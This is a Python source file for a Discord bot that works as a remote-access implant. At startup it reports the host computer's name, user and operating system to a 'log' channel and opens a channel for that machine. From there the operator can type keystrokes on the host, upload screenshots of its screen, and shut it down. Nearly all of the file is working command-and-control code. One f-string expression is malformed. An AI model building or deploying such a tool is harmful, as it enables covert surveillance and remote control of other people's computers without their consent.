import os
import subprocess
from getpass import getuser
from platform import uname
uname = uname()


import discord
from discord.ext import commands
from pyscreeze import screenshot as prtscn
import pyautogui
from core import TOKEN

intents = discord.Intents.default()
intents.messages = True
intents.message_content = True

bot = commands.Bot(command_prefix='$', intents=intents)


@bot.event
async def on_ready():
    logroom = getlog()
    await logroom.send(
        f"Logged from computer: {uname[1].lower()} \n With username : {getuser()} \n On OS: {uname[0]} \n Logged before: {uname[1].lower() in getnames():}")

    if uname[1].lower() in getnames():
        return
    else:

        await bot.guilds[0].create_text_channel(name=uname[1].lower(),category=await bot.guilds[0].create_category(name=getuser()))
bot.remove_command('help')
@bot.command()
async def purge(ctx):
    await ctx.channel.purge()
@bot.command()
async def help(ctx):
    for cmd in bot.commands:
        await ctx.channel.send(cmd.name)

@bot.command()
async def write(ctx, args):
    if ctx.channel.name != uname[1].lower():
        return
    try:
        pyautogui.write(args)
    except:
        await ctx.send("invalid argument")

@bot.command()
async def type(ctx, args):
    if ctx.channel.name != uname[1].lower():
        return
    try:
        argsray = args.split('|')
        for arg in argsray:
            pyautogui.press(arg)
    except:
        await ctx.send("invalid argument")

@bot.command()
async def screenshot(ctx):
    if ctx.channel.name != uname[1].lower():
        return


    try:
        if uname[0]== "Linux":
            i = 1 / 0
        img=prtscn('s.png')
        img.save('s.png')
        await ctx.channel.send(file=discord.File('s.png'))
        os.remove('s.png')
    except:
        await ctx.send("no")
@bot.command()
async def kill(ctx):
    if ctx.channel.name != uname[1].lower():
        return
    if uname[0]== "Linux":
        os.system("systemctl poweroff")
    if uname[0]== "Windows":
        subprocess.run(["shutdown", "/s", "/t", "0"])
def getlog():
    for channel in bot.guilds[0].channels:
        if channel.name == 'log':
            return channel
    return


def getnames():
    channels = []
    for channel in bot.guilds[0].channels:
        channels.append(channel.name)
    return channels

bot.run(TOKEN)